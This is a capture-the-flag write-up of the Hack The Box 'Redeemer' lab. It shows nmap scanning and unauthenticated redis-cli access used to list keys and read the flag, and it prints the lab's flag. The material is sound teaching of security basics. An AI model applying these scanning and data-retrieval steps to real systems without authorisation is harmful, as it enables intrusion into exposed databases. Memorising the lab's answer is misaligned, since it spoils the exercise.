# Hack The Box - Redeemer

## Machine Information

- **Platform:** Hack The Box
- **Machine:** Redeemer
- **Difficulty:** Easy
- **Category:** Starting Point - Tier 0
- **Target IP:** 10.129.90.208
- **Service:** Redis
- **Redis Version:** 5.0.7

## 1. Reconnaissance

First, I checked whether the target machine was reachable using ping.

Command:

```bash
ping -c 4 10.129.90.208
```

The target responded successfully with 0% packet loss.

## 2. Port Scanning

I scanned all TCP ports to identify open services.

Command:

```bash
nmap -p- --min-rate 1000 10.129.90.208
```

Result:

- Port: 6379/tcp
- State: Open
- Service: Redis

## 3. Service Version Detection

I performed a version scan on the discovered port.

Command:

```bash
nmap -sV -p 6379 10.129.90.208
```

Result:

- Service: Redis
- Version: 5.0.7
- Port: 6379

## 4. Connecting to Redis

I used the Redis command-line utility to connect to the target.

Command:

```bash
redis-cli -h 10.129.90.208
```

To verify the connection, I executed:

```redis
PING
```

Output:

```text
PONG
```

This confirmed that the Redis server was responding.

## 5. Database Enumeration

I checked the available Redis databases using:

```redis
INFO keyspace
```

Output:

```text
# Keyspace
db0:keys=4,expires=0,avg_ttl=0
```

This revealed that database 0 contained four keys.

## 6. Enumerating Keys

I listed all keys in the selected database.

Command:

```redis
KEYS *
```

Output:

```text
1) "numb"
2) "temp"
3) "stor"
4) "flag"
```

## 7. Retrieving Values

I used the GET command to retrieve the values stored in each key.

Commands:

```redis
GET numb
GET temp
GET stor
GET flag
```

Results:

| Key | Value |
|---|---|
| numb | bb2c8a7506ee45cc981eb88bb81dddab |
| temp | 1c98492cd337252698d0c5f631dfb7ae |
| stor | e80d635f95686148284526e1980740f8 |
| flag | 03e1d2b376c37ab3f5319922053953eb |

## 8. Flag

The flag was successfully retrieved using:

```redis
GET flag
```

Flag:

```text
03e1d2b376c37ab3f5319922053953eb
```

## 9. Important Commands Learned

| Command | Purpose |
|---|---|
| redis-cli | Redis command-line utility |
| PING | Test Redis connectivity |
| INFO keyspace | Display database keyspace information |
| SELECT 0 | Select database 0 |
| KEYS * | List all keys |
| GET flag | Retrieve a key's value |

## 10. What I Learned

- How to scan all TCP ports using Nmap.
- How to identify running services and their versions.
- How to connect to a remote Redis server.
- How to enumerate Redis databases and keys.
- How to retrieve stored values using Redis commands.

## Conclusion

I successfully completed the HTB Redeemer machine by identifying an exposed Redis service, enumerating its database, and retrieving the flag.